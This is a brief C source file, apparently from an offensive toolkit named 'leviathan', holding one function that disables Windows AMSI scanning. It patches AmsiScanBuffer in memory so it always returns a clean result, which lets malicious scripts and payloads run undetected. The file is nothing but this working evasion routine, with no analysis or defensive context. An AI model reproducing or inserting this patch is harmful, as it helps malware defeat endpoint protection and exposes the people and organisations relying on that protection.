#include "../include/leviathan.h"
void lv_bypass_amsi(void){HMODULE a=LoadLibraryA("amsi.dll");if(!a)return;u8*s=(u8*)GetProcAddress(a,"AmsiScanBuffer");if(s){DWORD o;VirtualProtect(s,6,0x40,&o);s[0]=0xB8;s[1]=0;s[2]=0;s[3]=0;s[4]=0;s[5]=0xC3;VirtualProtect(s,6,o,&o);}}
